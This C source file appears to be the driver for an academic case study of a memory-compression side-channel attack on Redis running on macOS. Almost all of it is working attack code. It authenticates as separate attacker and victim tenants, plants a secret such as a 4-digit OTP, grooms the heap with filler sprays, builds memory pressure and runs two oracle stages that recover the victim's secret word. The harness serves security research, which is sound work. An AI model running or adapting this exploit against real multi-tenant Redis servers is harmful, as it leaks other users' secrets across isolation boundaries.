/* Driver for the Redis decompression-oracle case study.
 * Flow: fixed layout -> pressure -> Stage 1 -> Stage 2 -> verify. */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <limits.h>
#include <errno.h>
#include <signal.h>
#include <sys/wait.h>
#include <unistd.h>

#include <mach/mach.h>
#include <mach/mach_vm.h>

#include <hiredis/hiredis.h>
#include "wkdm/wkdm.h"
#include "common.h"
#include "pressure.h"
#include "attack_redis_oracle.h"

/* AUTH'd connection; NULL on failure. */
static redisContext *redis_connect_auth(int port, const char *user, const char *pass) {
  redisContext *rc = redisConnect("127.0.0.1", port);
  if (!rc || rc->err) { if (rc) redisFree(rc); return NULL; }
  redisReply *r = redisCommand(rc, "AUTH %s %s", user, pass);
  if (!r || r->type == REDIS_REPLY_ERROR) {
    if (r) { fprintf(stderr, "[auth %s] %s\n", user, r->str ? r->str : "error"); freeReplyObject(r); }
    redisFree(rc);
    return NULL;
  }
  freeReplyObject(r);
  return rc;
}

/* Per-run unique key names; WKDM_RUN_ID shifts key names + spray index base
 * so multiple runs against the same redis don't collide. */
char g_probe_key[32]  = "probe";
char g_probe_key_a[32] = "probe:a";  /* fixed layout: probe allocated immediately before victim */
char g_victim_key[32] = "victim";
int  g_run_id = 0;
int  g_spray_base = 0;

#define DEFAULT_VICTIM_SECRET_OFF 1   /* default: secret goes at victim_value[1..4] */
#define RUN_ID_STRIDE        200000

enum {
  VICTIM_PROC_DRAIN = 1,
  VICTIM_PROC_ALLOC = 2,
  VICTIM_PROC_EXIT = 3,
};

typedef struct {
  uint32_t cmd;
  int32_t index;
  int32_t run_id;
  int32_t secret_len;
  uint8_t secret_bytes[FILLER_VALUE_LEN];
  char victim_key[sizeof(g_victim_key)];
} victim_proc_req_t;

typedef struct {
  int32_t rc;
} victim_proc_resp_t;

typedef struct {
  redisContext *inline_rc;
  int separate;
  pid_t pid;
  int cmd_w;
  int resp_r;
} victim_client_t;

typedef struct {
  double pre_spray_s;
  double layout_s;
  double evict_wait_s;
  double stage1_calibration_s;
  double stage1_search_s;
  double stage2_calibration_s;
  double stage2_search_s;
} phase_timings_t;

static double elapsed_since_s(uint64_t start_ns) {
  return (double)(now_ns() - start_ns) / 1e9;
}

static void split_stage_timing(double wall_s, const attack_stats_t *stats,
                               double *cal_s_out, double *search_s_out) {
  double cal_s = 0.0;
  double search_s = 0.0;

  if (stats) {
    cal_s = stats->calibration_s;
    search_s = stats->elapsed_s;
  }
  if (cal_s <= 0.0 && search_s <= 0.0 && wall_s > 0.0) {
    cal_s = wall_s;
  } else {
    double accounted_s = cal_s + search_s;
    if (wall_s > accounted_s) search_s += wall_s - accounted_s;
  }

  if (cal_s_out) *cal_s_out = cal_s;
  if (search_s_out) *search_s_out = search_s;
}

static void log_phase_timing_summary(const phase_timings_t *timings) {
  LOG_INFO("timing_summary pre_spray=%.2fs layout=%.2fs evict_wait=%.2fs stage1_cal=%.2fs stage1_search=%.2fs stage2_cal=%.2fs stage2_search=%.2fs\n",
           timings->pre_spray_s,
           timings->layout_s,
           timings->evict_wait_s,
           timings->stage1_calibration_s,
           timings->stage1_search_s,
           timings->stage2_calibration_s,
           timings->stage2_search_s);
}

static int bulk_spray(redisContext *c, int start, int count, int batch) {
  char *zero = calloc(1, FILLER_VALUE_LEN);
  int done = 0;
  while (done < count) {
    int k = (batch < count - done) ? batch : count - done;
    for (int i = 0; i < k; i++) {
      redisAppendCommand(c, "SET k:%09d %b", g_spray_base + start + done + i, zero, (size_t)FILLER_VALUE_LEN);
    }
    for (int i = 0; i < k; i++) {
      redisReply *r = NULL;
      redisGetReply(c, (void**)&r);
      if (r) freeReplyObject(r);
    }
    done += k;
  }
  free(zero);
  return 0;
}

/* Zero-filled 192-byte SDS; SETRANGE will populate the filler region. */
static int alloc_probe_key(redisContext *c, const char *key) {
  uint8_t zero[FILLER_VALUE_LEN] = {0};
  redisReply *r = redisCommand(c, "SET %s %b", key, zero, (size_t)FILLER_VALUE_LEN);
  if (!r) return -1;
  freeReplyObject(r);
  return 0;
}

static int alloc_probe(redisContext *c) {
  uint8_t zero[FILLER_VALUE_LEN] = {0};
  redisReply *r = redisCommand(c, "SET %s %b", g_probe_key, zero, (size_t)FILLER_VALUE_LEN);
  if (!r) return -1;
  freeReplyObject(r);
  return 0;
}

static int victim_secret_off(void) {
  return env_get_int("WKDM_VICTIM_SECRET_OFF",
                     DEFAULT_VICTIM_SECRET_OFF, 0, FILLER_VALUE_LEN - 4);
}

/* Zero-filled 192-byte SDS with secret bytes planted at victim_secret_off(). */
static int alloc_victim_key_bytes(redisContext *c, const char *key,
                                  const uint8_t *secret_bytes,
                                  int secret_len) {
  uint8_t zero[FILLER_VALUE_LEN] = {0};
  int off = victim_secret_off();

  if (!secret_bytes || secret_len <= 0 || secret_len > FILLER_VALUE_LEN - off) {
    return -1;
  }

  redisReply *r = redisCommand(c, "SET %s %b", key, zero, (size_t)FILLER_VALUE_LEN);
  if (!r) return -1;
  freeReplyObject(r);
  r = redisCommand(c, "SETRANGE %s %d %b", key, off, secret_bytes, (size_t)secret_len);
  if (!r) return -1;
  freeReplyObject(r);
  return 0;
}

static int victim_drain_redis(redisContext *c, int run_id, int index) {
  uint8_t zero_buf[FILLER_VALUE_LEN] = {0};
  char dkey[48];
  snprintf(dkey, sizeof dkey, "victim:drain:%06d:%09d", run_id, index);
  redisReply *r = redisCommand(c, "SET %s %b", dkey, zero_buf, (size_t)FILLER_VALUE_LEN);
  if (!r) return -1;
  freeReplyObject(r);
  return 0;
}

static int read_full_fd(int fd, void *buf, size_t len) {
  uint8_t *p = (uint8_t *)buf;
  size_t off = 0;
  while (off < len) {
    ssize_t n = read(fd, p + off, len - off);
    if (n == 0) return 0;
    if (n < 0) {
      if (errno == EINTR) continue;
      return -1;
    }
    off += (size_t)n;
  }
  return 1;
}

static int write_full_fd(int fd, const void *buf, size_t len) {
  const uint8_t *p = (const uint8_t *)buf;
  size_t off = 0;
  while (off < len) {
    ssize_t n = write(fd, p + off, len - off);
    if (n < 0) {
      if (errno == EINTR) continue;
      return -1;
    }
    off += (size_t)n;
  }
  return 0;
}

static void victim_process_loop(int cmd_r, int resp_w, int port,
                                const char *user, const char *pass) {
  redisContext *rc = redis_connect_auth(port, user, pass);
  victim_proc_resp_t resp = {.rc = rc ? 0 : -1};

  if (write_full_fd(resp_w, &resp, sizeof(resp)) < 0) _exit(2);
  if (!rc) _exit(2);

  for (;;) {
    victim_proc_req_t req;
    int rr = read_full_fd(cmd_r, &req, sizeof(req));
    if (rr <= 0) break;

    resp.rc = -1;
    if (req.cmd == VICTIM_PROC_DRAIN) {
      resp.rc = victim_drain_redis(rc, req.run_id, req.index);
    } else if (req.cmd == VICTIM_PROC_ALLOC) {
      resp.rc = alloc_victim_key_bytes(rc, req.victim_key,
                                      req.secret_bytes, req.secret_len);
    } else if (req.cmd == VICTIM_PROC_EXIT) {
      resp.rc = 0;
      (void)write_full_fd(resp_w, &resp, sizeof(resp));
      break;
    }

    if (write_full_fd(resp_w, &resp, sizeof(resp)) < 0) break;
  }

  redisFree(rc);
  _exit(0);
}

static int victim_client_start(victim_client_t *v, int port,
                               const char *user, const char *pass,
                               int separate) {
  memset(v, 0, sizeof(*v));
  v->cmd_w = -1;
  v->resp_r = -1;

  if (!separate) {
    v->inline_rc = redis_connect_auth(port, user, pass);
    return v->inline_rc ? 0 : -1;
  }

  int cmd_pipe[2] = {-1, -1};
  int resp_pipe[2] = {-1, -1};
  if (pipe(cmd_pipe) < 0) return -1;
  if (pipe(resp_pipe) < 0) {
    close(cmd_pipe[0]);
    close(cmd_pipe[1]);
    return -1;
  }

  pid_t child = fork();
  if (child < 0) {
    close(cmd_pipe[0]);
    close(cmd_pipe[1]);
    close(resp_pipe[0]);
    close(resp_pipe[1]);
    return -1;
  }

  if (child == 0) {
    close(cmd_pipe[1]);
    close(resp_pipe[0]);
    victim_process_loop(cmd_pipe[0], resp_pipe[1], port, user, pass);
  }

  close(cmd_pipe[0]);
  close(resp_pipe[1]);
  v->separate = 1;
  v->pid = child;
  v->cmd_w = cmd_pipe[1];
  v->resp_r = resp_pipe[0];

  victim_proc_resp_t ready = {0};
  if (read_full_fd(v->resp_r, &ready, sizeof(ready)) != 1 || ready.rc < 0) {
    close(v->cmd_w);
    close(v->resp_r);
    v->cmd_w = -1;
    v->resp_r = -1;
    (void)waitpid(child, NULL, 0);
    return -1;
  }
  return 0;
}

static int victim_client_request(victim_client_t *v, victim_proc_req_t *req) {
  if (!v->separate) {
    if (req->cmd == VICTIM_PROC_DRAIN) {
      return victim_drain_redis(v->inline_rc, req->run_id, req->index);
    }
    if (req->cmd == VICTIM_PROC_ALLOC) {
      return alloc_victim_key_bytes(v->inline_rc, req->victim_key,
                                    req->secret_bytes, req->secret_len);
    }
    return 0;
  }

  victim_proc_resp_t resp = {0};
  if (write_full_fd(v->cmd_w, req, sizeof(*req)) < 0) return -1;
  if (read_full_fd(v->resp_r, &resp, sizeof(resp)) != 1) return -1;
  return resp.rc;
}

static int victim_client_drain(victim_client_t *v, int index) {
  victim_proc_req_t req = {
    .cmd = VICTIM_PROC_DRAIN,
    .index = index,
    .run_id = g_run_id,
  };
  snprintf(req.victim_key, sizeof(req.victim_key), "%s", g_victim_key);
  return victim_client_request(v, &req);
}

static int victim_client_alloc_bytes(victim_client_t *v,
                                     const uint8_t *secret_bytes,
                                     int secret_len) {
  victim_proc_req_t req = {
    .cmd = VICTIM_PROC_ALLOC,
    .index = 0,
    .run_id = g_run_id,
    .secret_len = secret_len,
  };

  if (!secret_bytes || secret_len <= 0 || secret_len > FILLER_VALUE_LEN) {
    return -1;
  }
  memcpy(req.secret_bytes, secret_bytes, (size_t)secret_len);
  snprintf(req.victim_key, sizeof(req.victim_key), "%s", g_victim_key);
  return victim_client_request(v, &req);
}

static void victim_client_close(victim_client_t *v) {
  if (!v) return;
  if (v->separate) {
    if (v->cmd_w >= 0 && v->resp_r >= 0) {
      victim_proc_req_t req = {.cmd = VICTIM_PROC_EXIT};
      victim_proc_resp_t resp;
      if (write_full_fd(v->cmd_w, &req, sizeof(req)) == 0) {
        (void)read_full_fd(v->resp_r, &resp, sizeof(resp));
      }
    }
    if (v->cmd_w >= 0) close(v->cmd_w);
    if (v->resp_r >= 0) close(v->resp_r);
    if (v->pid > 0) {
      int status = 0;
      (void)waitpid(v->pid, &status, 0);
    }
  } else if (v->inline_rc) {
    redisFree(v->inline_rc);
  }
  memset(v, 0, sizeof(*v));
  v->cmd_w = -1;
  v->resp_r = -1;
}

static int normalize_run_id(int run_id) {
  int max_run_id = INT_MAX / RUN_ID_STRIDE;
  if (max_run_id <= 0) return 0;
  if (run_id < 0) run_id = -run_id;
  return run_id % (max_run_id + 1);
}

static int make_auto_run_id(int salt) {
  uint64_t mix = now_ns() ^ ((uint64_t)getpid() << 17) ^ ((uint64_t)(salt + 1) * 0x9e3779b97f4a7c15ULL);
  return normalize_run_id((int)(mix & 0x7fffffff));
}

static void set_run_namespace(int run_id) {
  g_run_id = normalize_run_id(run_id);
  g_spray_base = g_run_id * RUN_ID_STRIDE;
  snprintf(g_probe_key, sizeof g_probe_key, "probe:%06d", g_run_id);
  snprintf(g_probe_key_a, sizeof g_probe_key_a, "probe:%06d:a", g_run_id);
  snprintf(g_victim_key, sizeof g_victim_key, "victim:%06d", g_run_id);
}

enum { REDIS_SDS_HEADER_BUCKET = 0 };

static int parse_secret_charset(const char *raw, uint8_t *out, int cap) {
  int seen[256] = {0};
  int n = 0;

  if (!raw || raw[0] == '\0' || !out || cap <= 0) return 0;
  for (const unsigned char *p = (const unsigned char *)raw; *p; p++) {
    if (seen[*p]) continue;
    seen[*p] = 1;
    if (n < cap) out[n++] = *p;
  }
  return n;
}

static int charset_contains_byte(const uint8_t *charset, int charset_len, uint8_t b) {
  for (int i = 0; i < charset_len; i++) {
    if (charset[i] == b) return 1;
  }
  return 0;
}

static void log_secret_filter_status(uint32_t secret,
                                     const uint8_t *charset,
                                     int charset_len) {
  const uint8_t *bytes = (const uint8_t *)&secret;
  int all_in_charset = 1;
  for (int i = 0; i < 4; i++) {
    if (!charset_contains_byte(charset, charset_len, bytes[i])) all_in_charset = 0;
  }

  LOG_INFO("charset secret bytes=\"%c%c%c%c\" lower9=0x%03x upper22=0x%05x group=0x%04x bucket=%u in_charset=%s\n",
           bytes[0] >= 32 && bytes[0] <= 126 ? bytes[0] : '.',
           bytes[1] >= 32 && bytes[1] <= 126 ? bytes[1] : '.',
           bytes[2] >= 32 && bytes[2] <= 126 ? bytes[2] : '.',
           bytes[3] >= 32 && bytes[3] <= 126 ? bytes[3] : '.',
           secret & 0x1ffu,
           secret >> 10,
           (secret >> 10) >> 4,
           wk_hw_bucket(secret),
           all_in_charset ? "yes" : "no");

  if (!all_in_charset) {
    LOG_WARN("secret contains byte(s) outside WKDM_SECRET_CHARSET; filtered search may miss it\n");
  }
  if (wk_hw_bucket(secret) == REDIS_SDS_HEADER_BUCKET) {
    LOG_WARN("secret hashes to Redis SDS-header bucket %d; this layout excludes it\n",
             REDIS_SDS_HEADER_BUCKET);
  }
}

int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);
  signal(SIGPIPE, SIG_IGN);
  if (argc < 3) {
    fprintf(stderr, "usage: %s <redis_port> <secret_hex|secret_string|random> "
                    "[scan_lo_upper22 scan_hi_upper22]\n", argv[0]);
    return 1;
  }
  int port = atoi(argv[1]);
  const char *secret_arg = argv[2];
  uint32_t secret = (uint32_t)strtoul(secret_arg, NULL, 0);
  uint8_t victim_secret_bytes[FILLER_VALUE_LEN] = {0};
  int victim_secret_len = 4;
  memcpy(victim_secret_bytes, &secret, 4);
  uint8_t secret_charset[ATTACK_CHARSET_MAX] = {0};
  int secret_charset_len = parse_secret_charset(getenv("WKDM_SECRET_CHARSET"),
                                                secret_charset,
                                                ATTACK_CHARSET_MAX);
  int secret_word_index = env_get_int("WKDM_SECRET_WORD_INDEX", 0, 0,
                                      (FILLER_VALUE_LEN / 4) - 1);
  int secret_max_len = FILLER_VALUE_LEN - victim_secret_off();
  uint32_t scan_lo = 0, scan_hi = (1u << 22) - 1;
  if (argc >= 5) {
    scan_lo = (uint32_t)strtoul(argv[3], NULL, 0);
    scan_hi = (uint32_t)strtoul(argv[4], NULL, 0);
  }

  /* Numeric-OTP mode: secret is a 4-character ASCII decimal string.
   * If WKDM_NUMERIC_OTP=1 and the planted secret arg is "random", we
   * generate a random 4-digit OTP and pack it as the 32-bit secret_word
   * in little-endian order so byte[0] is the leftmost printable digit. */
  int numeric_otp = env_get_int("WKDM_NUMERIC_OTP", 0, 0, 1);
  if (secret_charset_len > 0 && numeric_otp) {
    LOG_WARN("WKDM_SECRET_CHARSET is set; disabling WKDM_NUMERIC_OTP digit-only search\n");
    numeric_otp = 0;
  }
  if (secret_charset_len > 0 && secret_arg) {
    int len = (int)strlen(secret_arg);
    if (strcmp(secret_arg, "random") == 0) {
      len = env_get_int("WKDM_SECRET_LEN", 4, 4, secret_max_len);
      srandom((unsigned)now_ns());
      for (int i = 0; i < len; i++) {
        victim_secret_bytes[i] = secret_charset[random() % secret_charset_len];
      }
    } else {
      if (len < 4 || len > secret_max_len) {
        fprintf(stderr, "charset secret length must be in [4, %d], got %d\n",
                secret_max_len, len);
        return 1;
      }
      for (int i = 0; i < len; i++) {
        if (!charset_contains_byte(secret_charset, secret_charset_len,
                                   (uint8_t)secret_arg[i])) {
          fprintf(stderr, "secret byte %d (0x%02x) is outside WKDM_SECRET_CHARSET\n",
                  i, (unsigned char)secret_arg[i]);
          return 1;
        }
        victim_secret_bytes[i] = (uint8_t)secret_arg[i];
      }
    }
    victim_secret_len = len;

    int target_off = secret_word_index * 4;
    if (target_off + 4 > victim_secret_len) {
      fprintf(stderr, "WKDM_SECRET_WORD_INDEX=%d requires at least %d secret bytes, got %d\n",
              secret_word_index, target_off + 4, victim_secret_len);
      return 1;
    }
    memcpy(&secret, victim_secret_bytes + target_off, 4);
    fprintf(stderr, "[WKDM-CHARSET] secret_len=%d target_word_index=%d target=\"%.4s\" secret_word=0x%08x charset_len=%d\n",
            victim_secret_len, secret_word_index,
            (const char *)(victim_secret_bytes + target_off),
            secret, secret_charset_len);
    log_secret_filter_status(secret, secret_charset, secret_charset_len);
  } else if (numeric_otp && secret_arg) {
    int len = (int)strlen(secret_arg);
    if (strcmp(secret_arg, "random") == 0) {
      srandom((unsigned)now_ns());
      /* Redraw PINs in WKdm bucket 0, which Stage 1 never tests (8% of PINs). */
      do {
        for (int i = 0; i < 4; i++) victim_secret_bytes[i] = (uint8_t)('0' + (random() % 10));
        memcpy(&secret, victim_secret_bytes, 4);
      } while (wk_hw_bucket(secret) == 0);
      fprintf(stderr, "[WKDM-OTP] generated random 4-digit OTP = \"%c%c%c%c\" (secret_word=0x%08x)\n",
              victim_secret_bytes[0], victim_secret_bytes[1],
              victim_secret_bytes[2], victim_secret_bytes[3], secret);
    } else if (len == 4) {
      /* Treat 4-char arg as ASCII OTP string. */
      memcpy(victim_secret_bytes, secret_arg, 4);
      memcpy(&secret, victim_secret_bytes, 4);
      fprintf(stderr, "[WKDM-OTP] 4-digit OTP = \"%.4s\" (secret_word=0x%08x)\n",
              secret_arg, secret);
    }
  } else {
    memcpy(victim_secret_bytes, &secret, 4);
  }

  /* WKDM_RUN_ID gives each run a disjoint key namespace and spray index
   * base; ':' separator matches ACL patterns ~probe:* / ~victim:* / ~k:*.
   * When unset, pick a fresh namespace per invocation. */
  const char *run_id_env = getenv("WKDM_RUN_ID");
  int auto_run_id = !(run_id_env && run_id_env[0]);
  int base_run_id = auto_run_id ? make_auto_run_id(0) : normalize_run_id(atoi(run_id_env));
  set_run_namespace(base_run_id);

  LOG_PHASE("Attacker start (redis case study)\n");
  LOG_INFO("port=%d secret=0x%08x scan=[0x%06x..0x%06x] run_id=%d probe_key=%s victim_key=%s spray_base=%d run_id_mode=%s numeric_otp=%d charset_len=%d victim_secret_off=%d secret_len=%d target_word_index=%d\n",
           port, secret, scan_lo, scan_hi, g_run_id, g_probe_key, g_victim_key, g_spray_base,
           auto_run_id ? "auto" : "explicit", numeric_otp, secret_charset_len,
           victim_secret_off(), victim_secret_len, secret_word_index);

  /* Two-tenant ACL mode is the only supported mode; setup_acl.sh provisions
   * users and admin-only CONFIG SETs out-of-band. */
  const char *atk_user = getenv("WKDM_ATTACKER_USER");
  const char *atk_pass = getenv("WKDM_ATTACKER_PASS");
  const char *vic_user = getenv("WKDM_VICTIM_USER");
  const char *vic_pass = getenv("WKDM_VICTIM_PASS");

  /* Match the paper threat boundary by default: the attacker harness and the
   * victim writer are separate OS processes. Set WKDM_VICTIM_SEPARATE_PROCESS=0
   * only for local debugging of the older inline harness path. */
  int separate_victim = env_get_int("WKDM_VICTIM_SEPARATE_PROCESS", 1, 0, 1);
  victim_client_t victim;
  if (victim_client_start(&victim, port, vic_user, vic_pass, separate_victim) < 0) {
    LOG_ERROR("victim client setup failed (separate_process=%d)\n", separate_victim);
    return 1;
  }

  redisContext *c = redis_connect_auth(port, atk_user, atk_pass);
  if (!c) {
    LOG_ERROR("attacker client setup failed\n");
    victim_client_close(&victim);
    return 1;
  }
  LOG_INFO("attacker=%s victim=%s victim_process=%s victim_pid=%d\n",
           atk_user, vic_user,
           victim.separate ? "separate" : "inline",
           victim.separate ? (int)victim.pid : 0);

  int layout_only = env_get_int("WKDM_LAYOUT_ONLY", 0, 0, 1);
  phase_timings_t timings = {0};
  int post_spray_start = PRE_SPRAY_COUNT;
  if (PRE_SPRAY_COUNT > 0) {
    LOG_PHASE("Pre-spray: %d fillers...\n", PRE_SPRAY_COUNT);
    uint64_t ts = now_ns();
    bulk_spray(c, 0, PRE_SPRAY_COUNT, 1000);
    timings.pre_spray_s += elapsed_since_s(ts);
  }

  int pad_extra = env_get_int("WKDM_LAYOUT_PAD", 16000, 0, 1000000);
  if (pad_extra > 0) bulk_spray(c, PRE_SPRAY_COUNT, pad_extra, 1000);
  post_spray_start += pad_extra;

  uint64_t layout_start = now_ns();
  int layout_rc = 0;
  LOG_PHASE("Fixed layout: 51 drains, probe_a, victim, probe, 70 fillers...\n");
  for (int d = 0; d < 51 && layout_rc == 0; d++) layout_rc = victim_client_drain(&victim, d);
  if (layout_rc == 0) layout_rc = alloc_probe_key(c, g_probe_key_a);
  if (layout_rc == 0) {
    layout_rc = victim_client_alloc_bytes(&victim, victim_secret_bytes,
                                          victim_secret_len);
  }
  if (layout_rc == 0) layout_rc = alloc_probe(c);
  if (layout_rc == 0) layout_rc = bulk_spray(c, post_spray_start, POST_SPRAY_COUNT, 1000);
  timings.layout_s += elapsed_since_s(layout_start);
  if (layout_rc < 0) {
    LOG_ERROR("fixed layout failed\n");
    redisFree(c);
    victim_client_close(&victim);
    return 2;
  }

  if (layout_only) {
    LOG_INFO("LAYOUT_ONLY PASS\n");
    log_phase_timing_summary(&timings);
    printf("\n===== RESULT =====\n");
    printf("layout_only: YES [OK]\n");
    redisFree(c);
    victim_client_close(&victim);
    return 0;
  }

  int fill_layout_after_seal = env_get_int("WKDM_FILL_LAYOUT_AFTER_SEAL", 1, 0, 1);
  if (fill_layout_after_seal) {
    int chunks_remaining = 255;
    int mag_fill_count = chunks_remaining * SLOTS_PER_CHUNK;
    int mag_fill_start = post_spray_start + POST_SPRAY_COUNT;
    uint64_t fill_start_ns = now_ns();
    LOG_PHASE("Layout fill: %d fillers...\n", mag_fill_count);
    bulk_spray(c, mag_fill_start, mag_fill_count, 1000);
    LOG_INFO("layout fill done in %.2fs (%d fillers)\n",
             elapsed_since_s(fill_start_ns), mag_fill_count);
  }

  {
    /* Warm key for the decomp trigger; short value is EMBSTR, outside bin-192. */
    redisReply *r = redisCommand(c, "SET %s w", DECOMP_WARM_KEY);
    if (r) freeReplyObject(r);
  }

  if (redis_enter_lowpage_mode(c) < 0) {
    LOG_WARN("redis_enter_lowpage_mode failed on attacker connection; continuing in SKIP-per-call mode\n");
  } else {
    LOG_INFO("attacker connection in low-page-dirty mode (NO-TOUCH ON, REPLY OFF)\n");
  }

  attack_ctx_t ctx = {
    .rc = c,
    .probe_key = g_probe_key,
    .numeric_otp = numeric_otp,
    .charset_len = secret_charset_len,
  };
  if (secret_charset_len > 0) {
    memcpy(ctx.charset, secret_charset, (size_t)secret_charset_len);
  }

  pressure_t pressure = {0};
  pin_perf_core(ATTACK_ATTACKER_CORE_TAG);
  uint64_t phys = get_phys_mem();
  int pressure_margin = env_get_int("WKDM_PRESSURE_MARGIN_MB", ATTACK_PRESSURE_MARGIN_MB, 1, 100000);
  int churn_workers   = env_get_int("WKDM_CHURN_WORKERS",     ATTACK_CHURN_WORKERS, 1, 32);
  int churn_window    = env_get_int("WKDM_CHURN_WINDOW_PCT",  ATTACK_CHURN_WINDOW_PCT, 1, 100);
  int cold_alloc_mb   = env_get_int("WKDM_COLD_ALLOC_MB",     ATTACK_COLD_ALLOC_MB, 0, 100000);
  ctx.pressure = &pressure;
  LOG_PHASE("Setting up memory pressure (margin=%dMB workers=%d window=%d%% cold=%dMB)...\n",
            pressure_margin, churn_workers, churn_window, cold_alloc_mb);
  if (setup_pressure(&pressure, phys,
                     pressure_margin,
                     churn_window,
                     churn_workers, ATTACK_CHURN_CORE_TAG_BASE, cold_alloc_mb) < 0) {
    LOG_ERROR("pressure setup failed\n");
    redisFree(c);
    victim_client_close(&victim);
    return 1;
  }

  int retries = env_get_int("WKDM_ATTACK_RETRIES", ATTACK_DEFAULT_RETRIES, 1, 10000);
  int margin  = env_get_int("WKDM_ATTACK_MARGIN",  ATTACK_CLASSIFY_MARGIN, 0, 10000);
  int stage1_retries_default = numeric_otp ? 16 : retries;
  int stage1_retries = env_get_int("WKDM_STAGE1_RETRIES", stage1_retries_default, 1, 10000);
  int stage2_retries = env_get_int("WKDM_STAGE2_RETRIES", retries, 1, 10000);
  int stage1_margin = env_get_int("WKDM_STAGE1_MARGIN", margin, 0, 10000);
  int stage2_margin = env_get_int("WKDM_STAGE2_MARGIN", margin, 0, 10000);
  int stage1_attempts_default = numeric_otp ? 2 : 3;
  int stage2_attempts_default = numeric_otp ? 1 : 2;
  int stage1_attempts = env_get_int("WKDM_STAGE1_ATTEMPTS", stage1_attempts_default, 1, 16);
  int stage2_attempts = env_get_int("WKDM_STAGE2_ATTEMPTS", stage2_attempts_default, 1, 16);

  {
    stage1_result_t s1 = {0};
    stage2_result_t s2 = {0};

      uint64_t evict_wait_start = now_ns();
      usleep((useconds_t)env_get_int("WKDM_EVICT_WAIT_MS", 2000, 0, 600000) * 1000u);
      timings.evict_wait_s += elapsed_since_s(evict_wait_start);

      calibration_t candidate_cal = {0};
      uint64_t candidate_cal_start = now_ns();
      int candidate_cal_rc = stage1_calibration_probe(&ctx, &candidate_cal);
      timings.stage1_calibration_s += elapsed_since_s(candidate_cal_start);
      if (candidate_cal_rc < 0) {
        LOG_ERROR("Stage 1 calibration failed\n");
        teardown_pressure(&pressure);
        redisFree(c);
        victim_client_close(&victim);
        return 3;
      }
      LOG_INFO("calibration hi=%d match=%d nomatch=%d\n",
               candidate_cal.hi,
               candidate_cal.match_delta,
               candidate_cal.nomatch_delta);

      int stage1_ok = 0;
      for (int s1_try = 0; s1_try < stage1_attempts; s1_try++) {
        if (s1_try == 0) LOG_PHASE("Running Stage 1...\n");
        else LOG_PHASE("Retrying Stage 1 (%d/%d)...\n", s1_try + 1, stage1_attempts);
        /* One of the two adjacent probes shares the victim's page. */
        ctx.probe_key = (s1_try % 2) ? g_probe_key_a : g_probe_key;
        LOG_INFO("Stage 1 probe key=%s\n", ctx.probe_key);
        memset(&s1, 0, sizeof(s1));
        uint64_t stage1_start = now_ns();
        int stage1_rc = run_stage1(&ctx, stage1_retries, stage1_margin, scan_lo, scan_hi,
                                   s1_try == 0 ? &candidate_cal : NULL, &s1);
        {
          double stage1_wall_s = elapsed_since_s(stage1_start);
          double stage1_cal_s = 0.0;
          double stage1_search_s = 0.0;
          split_stage_timing(stage1_wall_s, &s1.stats, &stage1_cal_s, &stage1_search_s);
          timings.stage1_calibration_s += stage1_cal_s;
          timings.stage1_search_s += stage1_search_s;
          LOG_INFO("Stage 1 timing attempt=%d calibration=%.2fs search=%.2fs total=%.2fs cumulative_cal=%.2fs cumulative_search=%.2fs\n",
                   s1_try + 1,
                   stage1_cal_s,
                   stage1_search_s,
                   stage1_wall_s,
                   timings.stage1_calibration_s,
                   timings.stage1_search_s);
        }
        if (stage1_rc == 0 && s1.found) {
          stage1_ok = 1;
          break;
        }
      }
      if (!stage1_ok) {
        LOG_ERROR("Stage 1 failed\n");
        teardown_pressure(&pressure);
        redisFree(c);
        victim_client_close(&victim);
        return 3;
      }
      LOG_INFO("Stage 1: upper=0x%08x bit9=%d in %.2fs\n",
               s1.recovered_upper, s1.recovered_bit9, s1.stats.elapsed_s);

      int stage2_ok = 0;
      for (int s2_try = 0; s2_try < stage2_attempts; s2_try++) {
        if (s2_try == 0) LOG_PHASE("Running Stage 2...\n");
        else LOG_PHASE("Retrying Stage 2 (%d/%d)...\n", s2_try + 1, stage2_attempts);
        memset(&s2, 0, sizeof(s2));
        uint64_t stage2_start = now_ns();
        int stage2_rc = run_stage2(&ctx, stage2_retries, stage2_margin,
                                   s1.recovered_upper, s1.recovered_bit9, &s2);
        {
          double stage2_wall_s = elapsed_since_s(stage2_start);
          double stage2_cal_s = 0.0;
          double stage2_search_s = 0.0;
          split_stage_timing(stage2_wall_s, &s2.stats, &stage2_cal_s, &stage2_search_s);
          timings.stage2_calibration_s += stage2_cal_s;
          timings.stage2_search_s += stage2_search_s;
          LOG_INFO("Stage 2 timing attempt=%d calibration=%.2fs search=%.2fs total=%.2fs cumulative_cal=%.2fs cumulative_search=%.2fs\n",
                   s2_try + 1,
                   stage2_cal_s,
                   stage2_search_s,
                   stage2_wall_s,
                   timings.stage2_calibration_s,
                   timings.stage2_search_s);
        }
        if (stage2_rc == 0 && s2.found) {
          stage2_ok = 1;
          break;
        }
      }
      if (!stage2_ok) {
        LOG_ERROR("Stage 2 failed\n");
        teardown_pressure(&pressure);
        redisFree(c);
        victim_client_close(&victim);
        return 3;
      }
      LOG_INFO("Stage 2: recovered=0x%08x in %.2fs\n",
               s2.recovered_word, s2.stats.elapsed_s);

    log_phase_timing_summary(&timings);
    printf("\n===== RESULT =====\n");
    printf("secret    length = %d\n", victim_secret_len);
    printf("target     index = %d\n", secret_word_index);
    printf("planted    secret = 0x%08x\n", secret);
    printf("recovered  word   = 0x%08x\n", s2.recovered_word);
    printf("match: %s\n", (s2.recovered_word == secret) ? "YES [OK]" : "NO [X]");

    teardown_pressure(&pressure);
    redisFree(c);
    victim_client_close(&victim);
    return (s2.recovered_word == secret) ? 0 : 5;
  }
}
